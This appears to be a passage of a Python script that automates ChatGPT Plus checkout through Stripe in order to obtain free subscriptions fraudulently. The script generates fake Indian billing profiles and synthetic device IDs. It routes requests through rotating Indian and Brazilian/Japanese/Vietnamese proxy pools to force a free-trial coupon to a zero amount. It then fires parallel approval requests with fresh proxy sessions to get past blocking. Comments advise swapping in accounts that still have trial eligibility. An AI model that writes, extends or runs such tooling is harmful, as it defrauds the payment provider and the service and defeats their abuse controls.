                    picked = in_list[in_cursor % len(in_list)]
                    in_cursor += 1
                in_i += 1
                plan.append((f"in{in_i}", "IN", picked, True))
        return plan

    # Legacy single-seed path (refresh sid only)
    in_i = 0
    pr_i = 0
    promo_geo = proxy_region_tag(br_seed) if br_seed else "BR"
    for i in range(n):
        use_promo = (i % 4 == 3) and bool(br_seed)
        if use_promo:
            pr_i += 1
            plan.append((f"pr{pr_i}", promo_geo or "BR", br_seed, pr_i > 1 or i > 0))
        else:
            in_i += 1
            plan.append((f"in{in_i}", "IN", in_seed, in_i > 1))
    return plan


def replay_once(
    token: str,
    in_proxy: str,
    br_proxy: str,
    out_dir: Path,
    poll_seconds: int,
    approve_workers: int,
    *,
    in_seed: str | None = None,
    br_seed: str | None = None,
    use_bridge_for_approve: bool = True,
    in_proxy_pool: list[str] | None = None,
    br_proxy_pool: list[str] | None = None,
    approve_start_in: int = 0,
    approve_start_br: int = 0,
    promo_region: str = "BR",
) -> dict:
    out_dir.mkdir(parents=True, exist_ok=True)
    session = requests.Session()
    profile = generate_indian_profile()
    # Per-attempt synthetic browser device id (not your real Chrome fingerprint).
    # Stable for checkout → promo update → approve within this attempt only.
    attempt_device_id = str(uuid.uuid4())
    save(out_dir, "00_generated_profile", data=profile)
    save(
        out_dir,
        "00_client_fingerprint",
        data={
            "note": "Synthetic client markers only — not a real browser TLS/canvas fingerprint",
            "oai_device_id": attempt_device_id,
            "oai_did_cookie": attempt_device_id,
            "user_agent": UA,
            "sec_ch_ua": f'"Google Chrome";v="{CHROME_MAJOR_VERSION}", "Not.A/Brand";v="8", "Chromium";v="{CHROME_MAJOR_VERSION}"',
            "sec_ch_ua_platform": "Windows",
            "billing_profile": profile,
            "stripe_guid_muid_sid": "random UUID per payment_method/confirm (not browser real)",
            "not_included": [
                "real session oai-did from ChatGPT app/Chrome",
                "Cloudflare / Sentinel / Turnstile tokens",
                "canvas/WebGL/audio fingerprints",
                "full cookie jar beyond oai-did",
            ],
        },
    )
    t0 = time.time()
    promo_geo = normalize_promo_region(promo_region)

    def elapsed() -> str:
        return f"{time.time() - t0:.1f}s"

    # Channel exit: IN only. Promo/price-down: selected BR|JP|VN.
    raw_in_region = proxy_region_tag(in_proxy) or "NONE"
    raw_br_region = proxy_region_tag(br_proxy) or "NONE"
    in_proxy = pin_channel_proxy(in_proxy)
    br_proxy = pin_promo_proxy(br_proxy, promo_geo)
    if in_seed:
        in_seed = pin_channel_proxy(in_seed)
    if br_seed:
        br_seed = pin_promo_proxy(br_seed, promo_geo)
    if in_proxy_pool:
        in_proxy_pool = [pin_channel_proxy(p) for p in in_proxy_pool]
    if br_proxy_pool:
        br_proxy_pool = [pin_promo_proxy(p, promo_geo) for p in br_proxy_pool]
    stripe_runtime = resolve_stripe_runtime_version(session, in_proxy)
    channel_geo = "IN"
    print(
        f"[mode5] proxy pin: channel {raw_in_region}->IN (UPI channel IN-only) ; "
        f"promo {raw_br_region}->{promo_geo}",
        flush=True,
    )
    print(
        f"[mode5] client markers: oai-did={attempt_device_id[:8]}… "
        f"UA=Chrome/{CHROME_MAJOR_VERSION} synthetic (not real browser FP); "
        f"Stripe.js={stripe_runtime}; "
        f"billing={profile.get('name')}/{profile.get('city')}",
        flush=True,
    )
    save(
        out_dir,
        "00_proxy_regions",
        data={
            "in_before": raw_in_region,
            "br_before": raw_br_region,
            "in_after": channel_geo,
            "br_after": promo_geo,
            "channel_geo": channel_geo,
            "promo_region": promo_geo,
        },
    )

    checkout_payload = {
        "plan_name": "chatgptplusplan",
        "billing_details": {"country": "IN", "currency": "INR"},
        "promo_campaign": {"promo_campaign_id": "plus-1-month-free", "is_coupon_from_query_param": False},
        "checkout_ui_mode": "hosted",
    }
    r = session.post(
        OAI_CHECKOUT,
        headers=oai_headers(token, device_id=attempt_device_id),
        json=checkout_payload,
        proxies=proxy_dict(in_proxy),
        timeout=DEFAULT_HTTP_TIMEOUT,
    )
    save(out_dir, "01_openai_checkout", r)
    require_ok(r, "openai_checkout")
    checkout = r.json()
    cs_id = checkout["checkout_session_id"]
    pk = checkout["publishable_key"]
    processor = checkout.get("processor_entity") or "openai_llc"
    client_secret = checkout.get("client_secret") or ""
    hosted_url = f"https://checkout.stripe.com/c/pay/{cs_id}"
    if "_secret_" in client_secret:
        hosted_url += "#" + client_secret.split("_secret_", 1)[1]
    trial_eligible = checkout.get("one_click_trial_eligible")
    returned_promo = checkout.get("promo_campaign")
    is_new_stripe = checkout.get("is_new_stripe_customer")
    print(
        f"[mode5] +{elapsed()} checkout ok cs={cs_id[:22]}... "
        f"trial_eligible={trial_eligible!r} server_promo={returned_promo!r} "
        f"is_new_stripe_customer={is_new_stripe!r}",
        flush=True,
    )
    # NOTE: 成功样本里 trial_eligible 也常是 False；真正有资格看 promo 后是否挂上
    # 「ChatGPT Plus - 1 Month Free Trial」100% coupon（amount→0）。

    client_session_id = str(uuid.uuid4())
    stripe_js_id = str(uuid.uuid4())
    init_form = {
        "browser_locale": "en-IN",
        "browser_timezone": "Asia/Kolkata",
        "redirect_type": "url",
        "elements_session_client[client_betas][0]": "custom_checkout_server_updates_1",
        "elements_session_client[client_betas][1]": "custom_checkout_manual_approval_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "chatgpt.com",
        "elements_session_client[stripe_js_id]": stripe_js_id,
        "elements_session_client[locale]": "en-IN",
        "elements_session_client[is_aggregation_expected]": "false",
        "key": pk,
        "_stripe_version": STRIPE_VERSION,
    }
    r = session.post(
        f"{STRIPE_API}/payment_pages/{cs_id}/init",
        headers=stripe_headers(),
        data=init_form,
        proxies=proxy_dict(in_proxy),
        timeout=DEFAULT_HTTP_TIMEOUT,
    )
    save(out_dir, "02_stripe_init", r)
    require_ok(r, "stripe_init")
    init = r.json()
    elements_session_id = find_string(init, "elements_session_id") or f"elements_session_{uuid.uuid4().hex[:6]}"
    bootstrap_amount = expected_amount(init)
    print(
        f"[mode5] +{elapsed()} stripe init ok amount={bootstrap_amount}",
        flush=True,
    )

    # V0 公式：同一 cs 上用「选中的 promo 区域出口」checkout/update 压到 0。
    # 只走 UI 下拉选中的区域（BR / JP / VN），不再自动串 VN。
    page = init
    amount = bootstrap_amount
    # (label, region, from_query, force_fresh_sid) — single selected promo geo only
    promo_plan: list[tuple[str, str, bool, bool]] = [
        (f"{promo_geo}-direct", promo_geo, False, False),
        (f"{promo_geo}-fresh-sid", promo_geo, False, True),
        (f"{promo_geo}-query", promo_geo, True, True),
        (f"{promo_geo}-fresh2", promo_geo, False, True),
        (f"{promo_geo}-query2", promo_geo, True, True),
    ]
    promo_proxy_used = br_proxy
    ssl_streak = 0
    promo_full_price_ok = 0  # update_ok but still full price (account often ineligible)
    for promo_try, (label, region, from_query, force_fresh) in enumerate(promo_plan, start=1):
        # Two live full-price updates: free coupon not applying — stop early.
        if promo_full_price_ok >= 2 and promo_try > 2:
            print(
                f"[mode5] +{elapsed()} stop promo early "
                f"(promo_full_price_ok={promo_full_price_ok}, still amount={amount}, region={promo_geo})",
                flush=True,
            )
            break
        # After repeated SSL on this geo, keep trying with fresh sid (same selected region).
        if ssl_streak >= 3 and promo_try > 3:
            print(
                f"[mode5] +{elapsed()} stop promo early (ssl_streak={ssl_streak}, region={promo_geo})",
                flush=True,
            )
            break

        seed = br_proxy
        if is_local_bridge_proxy(seed) and br_seed and not is_local_bridge_proxy(br_seed):
            seed = br_seed
        if force_fresh or "fresh" in label:
            promo_proxy_used = pin_promo_proxy(refresh_proxy_session_id(seed), promo_geo)
        else:
            promo_proxy_used = pin_promo_proxy(seed, promo_geo)

        update_payload = {
            "checkout_session_id": cs_id,
            "processor_entity": processor,
            "plan_name": "chatgptplusplan",
            "price_interval": "month",
            "seat_quantity": 1,
            "promo_campaign": {
                "promo_campaign_id": FREE_PROMO_CAMPAIGN_ID,
                "is_coupon_from_query_param": from_query,
            },
        }
        try:
            r = session.post(
                OAI_UPDATE,
                headers=oai_headers(
                    token,
                    "/backend-api/payments/checkout/update",
                    device_id=attempt_device_id,
                ),
                json=update_payload,
                proxies=proxy_dict(promo_proxy_used),
                timeout=PROMO_HTTP_TIMEOUT,
            )
            save(out_dir, f"02c_openai_checkout_update_{promo_try:02d}_{label}", r)
            require_ok(r, "openai_checkout_update")
            update_ok = True
            try:
                update_ok = r.json().get("success") is not False
            except Exception:
                pass
            ssl_streak = 0
        except Exception as exc:
            err = str(exc)
            is_ssl = "ssl" in err.lower() or "eof" in err.lower() or "timeout" in err.lower()
            if is_ssl:
                ssl_streak += 1
            print(
                f"[mode5] +{elapsed()} promo {label} update error: {exc}",
                flush=True,
            )
            continue

        try:
            r = session.post(
                f"{STRIPE_API}/payment_pages/{cs_id}/init",
                headers=stripe_headers(),
                data=init_form,
                proxies=proxy_dict(in_proxy),
                timeout=DEFAULT_HTTP_TIMEOUT,
            )
            save(out_dir, f"02d_stripe_init_after_openai_update_{promo_try:02d}_{label}", r)
            require_ok(r, "stripe_reinit_after_update")
        except Exception as exc:
            print(
                f"[mode5] +{elapsed()} promo {label} reinit error: {exc}",
                flush=True,
            )
            continue

        page = r.json()
        elements_session_id = find_string(page, "elements_session_id") or elements_session_id
        amount = expected_amount(page)
        coupon_info = extract_free_trial_coupon_info(page)
        print(
            f"[mode5] +{elapsed()} promo try={promo_try}/{len(promo_plan)} "
            f"label={label} region={region} query_param={from_query} "
            f"update_ok={update_ok} amount={amount} "
            f"free_coupon={coupon_info.get('has_free_trial_coupon')} "
            f"coupon_names={coupon_info.get('coupon_names') or []}",
            flush=True,
        )
        if amount == "0" or coupon_info.get("has_free_trial_coupon"):
            if amount != "0" and coupon_info.get("has_free_trial_coupon"):
                # Rare: coupon present but amount path misread — re-read amount.
                amount = expected_amount(page)
            # Keep successful promo route for later stripe candidate list only when not bridge.
            if amount == "0" and not is_local_bridge_proxy(promo_proxy_used):
                br_proxy = promo_proxy_used
            if amount == "0":
                break
        if update_ok and str(amount).isdigit() and int(amount) > 50_000:
            promo_full_price_ok += 1
            if not coupon_info.get("has_free_trial_coupon"):
                print(
                    f"[mode5] +{elapsed()} 诊断: OpenAI update 返回 success，但 Stripe 未挂 Free Trial coupon "
                    f"(discount_count={coupon_info.get('discount_count')}) → 账号侧未给免费用，不是代理断连",
                    flush=True,
                )

    pm_types = (page.get("payment_method_types") or []) + (page.get("ordered_payment_method_types") or [])
    pm_types_flat = [str(x).lower() for x in pm_types]
    last_coupon = extract_free_trial_coupon_info(page) if isinstance(page, dict) else {}
    if amount != "0" or "upi" not in pm_types_flat:
        raise RuntimeError(
            f"upi_zero_not_reached: amount={amount} (need 0), upi_offered={'upi' in pm_types_flat}, "
            f"pm_types={pm_types}, trial_eligible={trial_eligible!r}, "
            f"is_new_stripe_customer={is_new_stripe!r}, promo_region={promo_geo}, "
            f"free_coupon={last_coupon.get('has_free_trial_coupon')}, "
            f"coupon_names={last_coupon.get('coupon_names') or []}; "
            f"OpenAI 未给此账号挂「1 Month Free Trial」100% coupon"
            f"（update 可能 success 但仍全价）→ 换真有试用资格的号；"
            f"代理/线程正常，不是程序没压价"
        )
    print(
        f"[mode5] +{elapsed()} zero+UPI ready amount=0 "
        f"coupon={last_coupon.get('coupon_names') or ['(zero amount)']}",
        flush=True,
    )

    stripe_candidates = unique([br_proxy, in_proxy])
    update_form = {
        "tax_region[country]": profile["country"],
        "tax_region[line1]": profile["line1"],
        "tax_region[city]": profile["city"],
        "tax_region[postal_code]": profile["postal_code"],
        "tax_region[state]": profile["state"],
        "elements_session_client[client_betas][0]": "custom_checkout_server_updates_1",
        "elements_session_client[client_betas][1]": "custom_checkout_manual_approval_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "chatgpt.com",
        "elements_session_client[session_id]": elements_session_id,
        "elements_session_client[stripe_js_id]": client_session_id,
        "elements_session_client[locale]": "en-IN",
        "elements_session_client[is_aggregation_expected]": "false",
        "key": pk,
        "_stripe_version": STRIPE_VERSION,
    }
    r = post_form_fallback(session, f"{STRIPE_API}/payment_pages/{cs_id}", update_form, stripe_candidates, out_dir, "03_stripe_update")
    require_ok(r, "stripe_update")
    page = r.json()
    amount = expected_amount(page)
    if amount != "0":
        raise RuntimeError(
            f"upi_zero_lost_after_tax: amount={amount} after tax_region (was 0 after promo)"
        )

    billing = {
        "billing_details[name]": profile["name"],
        "billing_details[email]": profile["email"],
        "billing_details[address][country]": profile["country"],
        "billing_details[address][line1]": profile["line1"],
        "billing_details[address][city]": profile["city"],
        "billing_details[address][postal_code]": profile["postal_code"],
        "billing_details[address][state]": profile["state"],
    }
    config_id = find_string(page, "config_id") or str(uuid.uuid4())
    zero_due = str(amount) == "0"
    pm_form = {
        **billing,
        "type": "upi",
        "payment_user_agent": f"stripe.js/{stripe_runtime}; stripe-js-v3/{stripe_runtime}; payment-element; deferred-intent",
        "referrer": "https://chatgpt.com",
        "time_on_page": "31000",
        "client_attribution_metadata[client_session_id]": client_session_id,
        "client_attribution_metadata[checkout_session_id]": cs_id,
        "client_attribution_metadata[merchant_integration_source]": "elements",
        "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
        "client_attribution_metadata[merchant_integration_version]": "2021",
        "client_attribution_metadata[payment_method_selection_flow]": "automatic",
        "client_attribution_metadata[elements_session_id]": elements_session_id,
        "client_attribution_metadata[elements_session_config_id]": config_id,
        "client_attribution_metadata[checkout_config_id]": config_id,
        "guid": str(uuid.uuid4()),
        "muid": str(uuid.uuid4()),
        "sid": str(uuid.uuid4()),
        "key": pk,
        "_stripe_version": STRIPE_VERSION,
    }
    # PIX/UPI free path: omit deferred when due=0 (mode7 pattern).
    if not zero_due:
        pm_form["client_attribution_metadata[payment_intent_creation_flow]"] = "deferred"
    r = post_form_fallback(session, f"{STRIPE_API}/payment_methods", pm_form, stripe_candidates, out_dir, "04_stripe_payment_method")
    require_ok(r, "stripe_payment_method")
    pm_id = r.json()["id"]

    confirm_form = {
        "guid": str(uuid.uuid4()),
        "muid": str(uuid.uuid4()),
        "sid": str(uuid.uuid4()),
        "payment_method": pm_id,
        "init_checksum": find_string(page, "init_checksum") or find_string(init, "init_checksum") or "",
        "version": stripe_runtime,
        "expected_amount": amount,
        "expected_payment_method_type": "upi",
        "return_url": openai_return_url(cs_id, processor, find_string(page, "stripe_hosted_url") or hosted_url),
        "elements_session_client[client_betas][0]": "custom_checkout_server_updates_1",
        "elements_session_client[client_betas][1]": "custom_checkout_manual_approval_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "chatgpt.com",
        "elements_session_client[session_id]": elements_session_id,
        "elements_session_client[stripe_js_id]": client_session_id,
        "elements_session_client[locale]": "en-IN",
        "elements_session_client[is_aggregation_expected]": "false",
        "client_attribution_metadata[client_session_id]": client_session_id,
        "client_attribution_metadata[checkout_session_id]": cs_id,
        "client_attribution_metadata[merchant_integration_source]": "checkout",
        "client_attribution_metadata[merchant_integration_version]": "custom",
        "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
        "client_attribution_metadata[payment_method_selection_flow]": "automatic",
        "client_attribution_metadata[elements_session_id]": elements_session_id,
        "client_attribution_metadata[elements_session_config_id]": config_id,
        "client_attribution_metadata[checkout_config_id]": config_id,
        "elements_options_client[saved_payment_method][enable_save]": "never",
        "elements_options_client[saved_payment_method][enable_redisplay]": "never",
        "consent[terms_of_service]": "accepted",
        "key": pk,
        "_stripe_version": STRIPE_VERSION,
    }
    if not zero_due:
        confirm_form["client_attribution_metadata[payment_intent_creation_flow]"] = "deferred"
    r = post_form_fallback(session, f"{STRIPE_API}/payment_pages/{cs_id}/confirm", confirm_form, stripe_candidates, out_dir, "05_stripe_confirm")
    require_ok(r, "stripe_confirm")
    print(f"[mode5] +{elapsed()} confirm ok — approve+poll (V0 hybrid)", flush=True)

    # --- Approve + poll (V0 hybrid, improved) ---
    # Free SI only materializes after OpenAI approve. E:\upi success needed
    # several approve attempts (blocked/exception → approved on #4) with
    # DISTINCT sticky SIDs. Shared bridge SID → all blocked. Each approve uses
    # its own seed+sid (+ private bridge). Poll runs in parallel with approves.
    # Allow higher concurrency (UI default 10); hard ceiling 16 to avoid proxy thrash.
    workers = max(1, min(int(approve_workers), 16))
    seed_in = in_seed or in_proxy
    seed_br = br_seed or br_proxy
    if is_local_bridge_proxy(seed_in) or is_local_bridge_proxy(seed_br):
        print(
            "[mode5] warn: approve seeds look like local bridges; diversify may be weak",
            flush=True,
        )
    approve_plan = build_approve_plan(
        seed_in,
        seed_br,
        workers,
        in_pool=in_proxy_pool,
        br_pool=br_proxy_pool,
        start_in=approve_start_in,
        start_br=approve_start_br,
    )
    # Dedup check for logging (unique upstream lines in this wave)
    uniq_seeds = len({row[2] for row in approve_plan})
    print(
        f"[mode5] +{elapsed()} approve plan={len(approve_plan)} "
        f"unique_proxies={uniq_seeds}/{len(approve_plan)} "
        f"labels={[row[0] for row in approve_plan]} bridge={use_bridge_for_approve}",
        flush=True,
    )

    approve_results: list[dict] = []
    approve_lock = threading.Lock()
    approve_done = threading.Event()
    link_found = threading.Event()

    def _approve_worker(label: str, region: str, seed: str, fresh: bool) -> None:
        if approve_done.is_set() or link_found.is_set():
            return
        item = approve_once_with_optional_bridge(
            token,
            processor,
            cs_id,
            seed,
            region,
            out_dir,
            label,
            fresh_sid=fresh,
            use_bridge=use_bridge_for_approve and not is_local_bridge_proxy(seed),
            device_id=attempt_device_id,
        )
        state = approval_result_state(item)
        with approve_lock:
            approve_results.append(item)
        print(f"[approve] label={label} region={region} result={state}", flush=True)
        if state == "approved":
            approve_done.set()

    threads: list[threading.Thread] = []
    # Fire guns nearly together; stop launching once any approved/link.
    for i, (label, region, seed, fresh) in enumerate(approve_plan):
        if approve_done.is_set() or link_found.is_set():
            break
        t = threading.Thread(
            target=_approve_worker,
            args=(label, region, seed, fresh),
            daemon=True,
        )
        threads.append(t)
        t.start()
        if i < len(approve_plan) - 1:
            time.sleep(0.04 if i < 4 else 0.06)

    details: dict = {}
    final: dict = {}
    # Poll while approves run; exit ASAP when link found OR all guns finished
    # without approved (do not burn full poll_budget on all-blocked waves).
    poll_budget = max(10, min(int(poll_seconds) + 2, 28))
    deadline = time.time() + poll_budget
    poll_i = 0
    while time.time() < deadline and not link_found.is_set():
        poll_i += 1
        alive = any(t.is_alive() for t in threads)
        if not alive and not approve_done.is_set() and poll_i >= 2:
            # Main wave finished with no approved — stop waiting for SI.
            break
        for proxy in unique([in_proxy, br_proxy]):
            try:
                r = stripe_details(
                    session, cs_id, pk, elements_session_id, client_session_id, proxy
                )
            except requests.RequestException as exc:
                save(
                    out_dir,
                    f"07_stripe_details_poll_{poll_i:02d}_error",
                    data={"error": str(exc)},
                )
                continue
            save(out_dir, f"07_stripe_details_poll_{poll_i:02d}", r)
            if not r.ok:
                continue
            details = r.json()
            final = extract_upi_result(details)
            if final.get("final_upi_link"):
                link_found.set()
                break
            # Do NOT fail-fast on setup_attempt_failed while approve is still
            # running: concurrent SI reads often show a stale decline *before*
            # the winning approve lands.
            code = str(final.get("provider_error_code") or "").lower()
            if (
                approve_done.is_set()
                and code in {"setup_attempt_failed", "generic_decline"}
                and poll_i >= 4
            ):
                print(
                    f"[mode5] +{elapsed()} SI error after approve code={code} "
                    f"(will try post-approve poll / soft recovery)",
                    flush=True,
                )
                break
        if link_found.is_set():
            break
        if not alive and approve_done.is_set() and poll_i >= 6:
            # Approved but no link after a few polls — leave for post-approve poll.
            break
        time.sleep(0.25 if approve_done.is_set() else 0.4)

    for t in threads:
        t.join(timeout=0.25 if link_found.is_set() or approve_done.is_set() else 0.6)
    save(out_dir, "06_openai_approve_summary", data=list(approve_results))

    approved = any(approval_result_state(x) == "approved" for x in approve_results)
    approve_states = [approval_result_state(x) for x in approve_results]
    print(
        f"[mode5] +{elapsed()} approve done approved={approved} "
        f"states={approve_states} link={bool(final.get('final_upi_link'))}",
        flush=True,
    )

    def _poll_for_link(tag: str, rounds: int, sleep_s: float = 0.65) -> None:
        nonlocal details, final
        for poll_j in range(1, rounds + 1):
            if final.get("final_upi_link"):
                return
            for proxy_p in unique([in_proxy, br_proxy]):
                try:
                    r = stripe_details(
                        session, cs_id, pk, elements_session_id, client_session_id, proxy_p
                    )
                except requests.RequestException:
                    continue
                save(out_dir, f"07_stripe_details_{tag}_{poll_j:02d}", r)
                if not r.ok:
                    continue
                details = r.json()
                final = extract_upi_result(details)
                if final.get("final_upi_link"):
                    link_found.set()
                    return
            time.sleep(sleep_s)

    # Critical: approved but no link yet (race with early SI error) → keep polling.
    # Keep recovery; only trim round counts slightly (v3c) — never skip this path.
    if not final.get("final_upi_link") and approved:
        print(
            f"[mode5] +{elapsed()} post-approve materialize poll (approved but no UPI link yet)",
            flush=True,
        )
        _poll_for_link("post_approve", 12, 0.5)

    # Stripe can approve the Checkout submission while the detached pm_* is
    # left in setup_attempt_failed.  One same-CS recovery mirrors the hosted
    # checkout: refresh init, submit UPI payment_method_data inline, reapprove,
    # and poll the same payment_pages endpoint.  The outer attempt still owns
    # any later rebuild, so this remains bounded to one recovery wave.
    if (
        not final.get("final_upi_link")
        and approved
        and str(final.get("provider_error_code") or "").lower()
        in {"setup_attempt_failed", "generic_decline"}
    ):
        print(
            f"[mode5] +{elapsed()} inline UPI recovery after "
            f"{final.get('provider_error_code')}",
            flush=True,
        )
        recovery_js_id = str(uuid.uuid4())
        try:
            recovery_init_form = dict(init_form)
            recovery_init_form["elements_session_client[stripe_js_id]"] = recovery_js_id
            recovery_response = post_form_fallback(
                session,
                f"{STRIPE_API}/payment_pages/{cs_id}/init",
                recovery_init_form,
                stripe_candidates,
                out_dir,
                "09_stripe_init_inline_recovery",
            )
            require_ok(recovery_response, "stripe_inline_recovery_init")
            recovery_page = recovery_response.json()
            recovery_amount = expected_amount(recovery_page)
            if recovery_amount != "0":
                raise RuntimeError(
                    f"inline recovery lost zero amount: {recovery_amount}"
                )
            recovery_elements_id = (
                find_string(recovery_page, "elements_session_id") or elements_session_id
            )
            recovery_config_id = find_string(recovery_page, "config_id") or config_id
            recovery_hosted_url = (
                find_string(recovery_page, "stripe_hosted_url") or hosted_url
            )
            inline_form = build_upi_inline_confirm_form(
                billing=billing,
                cs_id=cs_id,
                processor=processor,
                hosted_url=recovery_hosted_url,
                pk=pk,
                stripe_runtime=stripe_runtime,
                elements_session_id=recovery_elements_id,
                stripe_js_id=recovery_js_id,
                config_id=recovery_config_id,
                init_checksum=(
                    find_string(recovery_page, "init_checksum")
                    or find_string(page, "init_checksum")
                    or find_string(init, "init_checksum")
                    or ""
                ),
                amount=recovery_amount,
            )
            confirm_response = post_form_fallback(
                session,
                f"{STRIPE_API}/payment_pages/{cs_id}/confirm",
                inline_form,
                stripe_candidates,
                out_dir,
                "10_stripe_confirm_inline_recovery",
            )
            require_ok(confirm_response, "stripe_inline_recovery_confirm")
            recovery_details = confirm_response.json()
            recovery_final = extract_upi_result(recovery_details)
            if recovery_final.get("final_upi_link"):
                final = recovery_final
                link_found.set()
            else:
                # Use a fresh approve SID; the original approved shot is tied
                # to the detached payment method attempt.
                recovery_seed = seed_in or in_proxy
                recovery_item = approve_once_with_optional_bridge(
                    token,
                    processor,
                    cs_id,
                    recovery_seed,
                    "IN",
                    out_dir,
                    "inline-recovery",
                    fresh_sid=True,
                    use_bridge=use_bridge_for_approve and not is_local_bridge_proxy(recovery_seed),
                    device_id=attempt_device_id,
                )
                with approve_lock:
                    approve_results.append(recovery_item)
                elements_session_id = recovery_elements_id
                client_session_id = recovery_js_id
                config_id = recovery_config_id
                _poll_for_link("inline_recovery", 12, 0.5)
        except Exception as exc:
            print(
                f"[mode5] +{elapsed()} inline UPI recovery failed: {exc}",
                flush=True,
            )

    # Wave-2 parallel recovery: fire far IN lines together (not sequential 95s path).
    # Skip entirely when main wave already produced a link.
    if not final.get("final_upi_link") and not approved:
        used_seeds = {row[2] for row in approve_plan}
        in_list = list(in_proxy_pool or [])
        br_list = list(br_proxy_pool or [])
        rec_jobs: list[tuple[str, str, str]] = []
        if in_list:
            base = (int(approve_start_in) + max(len(approve_plan), 10) + 5) % len(in_list)
            for step in range(len(in_list)):
                seed = in_list[(base + step * 2) % len(in_list)]  # stride 2 → skip neighbors
                if seed in used_seeds:
                    continue
                rec_jobs.append((f"rec_in{len(rec_jobs)+1}", "IN", seed))
                if len(rec_jobs) >= 4:
                    break
        if br_list and len(rec_jobs) < 5:
            bbase = (int(approve_start_br) + 11) % len(br_list)
            rec_jobs.append((f"rec_{promo_geo.lower()}", promo_geo, br_list[bbase]))
        if rec_jobs:
            print(
                f"[mode5] +{elapsed()} approve wave-2 parallel recovery "
                f"n={len(rec_jobs)} far exits",
                flush=True,
            )
            rec_threads: list[threading.Thread] = []
            for label, region, seed in rec_jobs:
                if approve_done.is_set() or link_found.is_set():
                    break

                def _rec(lab: str = label, reg: str = region, sd: str = seed) -> None:
                    if approve_done.is_set() or link_found.is_set():
                        return
                    item = approve_once_with_optional_bridge(
                        token,
                        processor,
                        cs_id,
                        sd,
                        reg,
                        out_dir,
                        lab,
                        fresh_sid=True,
                        use_bridge=use_bridge_for_approve and not is_local_bridge_proxy(sd),
                        device_id=attempt_device_id,
                    )
                    st = approval_result_state(item)
                    with approve_lock:
                        approve_results.append(item)
                    print(f"[approve] label={lab} region={reg} result={st}", flush=True)
                    if st == "approved":
                        approve_done.set()

                t = threading.Thread(target=_rec, daemon=True)
                rec_threads.append(t)
                t.start()
                time.sleep(0.05)
            # Short wait for wave-2 (do not re-enter long poll budget).
            rec_deadline = time.time() + 14
            while time.time() < rec_deadline and not approve_done.is_set() and not link_found.is_set():
                if not any(t.is_alive() for t in rec_threads):
                    break
                time.sleep(0.3)
            for t in rec_threads:
                t.join(timeout=0.2)
            if approve_done.is_set() and not final.get("final_upi_link"):
                _poll_for_link("recovery", 8, 0.4)
        save(out_dir, "06_openai_approve_summary", data=list(approve_results))
        approved = any(approval_result_state(x) == "approved" for x in approve_results)
        approve_states = [approval_result_state(x) for x in approve_results]

    # Never spend 30s+ on pm-rebuild when approve side is all blocked/transport.
    # Next attempt rotates IN window — that is the high-yield recovery.
    hard_fail_states = {"blocked", "transport_error"}
    all_hard = bool(approve_states) and all(
        str(s).lower() in hard_fail_states for s in approve_states
    )
    if (
        not final.get("final_upi_link")
        and amount == "0"
        and not approved
        and all_hard
    ):
        print(
            f"[mode5] +{elapsed()} skip pm-rebuild "
            f"(all {len(approve_states)} approve hard-fail) → next attempt faster",
            flush=True,
        )

    if final.get("final_upi_link"):
        print(f"[mode5] +{elapsed()} UPI link ready", flush=True)
    else:
        print(
            f"[mode5] +{elapsed()} no UPI link approved={approved} states={approve_states}",
            flush=True,
        )

    approve_data = next(
        (
            x.get("data")
            for x in approve_results
            if isinstance(x.get("data"), dict) and str(x["data"].get("result") or "").lower() == "approved"
        ),
        None,
    )
    ok = bool(final.get("final_upi_link"))
    if ok:
        stage = "upi_ok"
    elif any(s == "invalid_promotion" for s in approve_states):
        stage = "openai_approve_invalid_promotion"
    elif any(s == "blocked" for s in approve_states) and not approved:
        stage = "openai_approval_blocked"
    elif approved:
        stage = "upi_link_not_materialized_after_approve"
    else:
        stage = "upi_approve_or_poll_failed"

    result = {
        "ok": ok,
        "stage": stage,
        "checkout_session_id": cs_id,
        "processor_entity": processor,
        "checkout_amount_minor": amount,
        "checkout_amount_is_zero": amount == "0",
        "payment_method_id": pm_id,
        "openai_approve_result": (
            approve_data.get("result") if isinstance(approve_data, dict) else None
        ),
        "openai_approve_states": approve_states,
        "elapsed_seconds": round(time.time() - t0, 1),
        "error": "" if ok else stage,
        **final,
    }
    save(out_dir, "08_result", data=result)
    return result


def parse_index(value: str, size: int) -> int:
    if value == "auto":
        return 0
    idx = int(value)
    if idx < 0 or idx >= size:
        raise ValueError(f"proxy index {idx} out of range 0..{size - 1}")
    return idx


def main() -> int:
    ap = argparse.ArgumentParser(description="Replay recovered Mode5 backend-equivalent flow without oaipay.")
    ap.add_argument("--token-file", default="access_token.txt")
    ap.add_argument("--in-proxies", default="IN代理池.txt")
    ap.add_argument("--br-proxies", default="BR代理池.txt")
    ap.add_argument("--out-dir", default="oaipay_recon/mode5_minimal_equivalent_run")
    ap.add_argument("--in-index", default="0")
    ap.add_argument("--br-index", default="0")
    ap.add_argument("--attempts", type=int, default=1, help="Rotate IN/BR indexes after failures.")
    ap.add_argument("--poll-seconds", type=int, default=60)
    ap.add_argument(
        "--approve-workers",
        type=int,
        default=DEFAULT_APPROVE_WORKERS,
        help="Concurrent OpenAI approve calls across BR/IN routes (default: 2; higher values increase risk/duplicate attempts).",
    )
    ap.add_argument("--no-bridge", action="store_true", help="Use proxy pool entries directly instead of the local HTTP/1.0 CONNECT bridge.")
    args = ap.parse_args()

    token = load_token(Path(args.token_file))
    in_pool = load_proxy_pool(Path(args.in_proxies))
    br_pool = load_proxy_pool(Path(args.br_proxies))
    start_in = parse_index(args.in_index, len(in_pool))
    start_br = parse_index(args.br_index, len(br_pool))
    root = Path(args.out_dir)

    last_error = None
    for attempt in range(1, max(1, args.attempts) + 1):
        in_idx = (start_in + attempt - 1) % len(in_pool)
        br_idx = (start_br + attempt - 1) % len(br_pool)
        out_dir = root / f"attempt_{attempt:02d}_in{in_idx}_br{br_idx}"
        in_server = br_server = None
        try:
            in_proxy = in_pool[in_idx]
            br_proxy = br_pool[br_idx]
            if not args.no_bridge:
                in_server, in_proxy = start_proxy10_bridge(in_proxy)
                br_server, br_proxy = start_proxy10_bridge(br_proxy)
            result = replay_once(token, in_proxy, br_proxy, out_dir, args.poll_seconds, args.approve_workers)
            print(json.dumps(result, ensure_ascii=False, indent=2))
            if result.get("ok"):
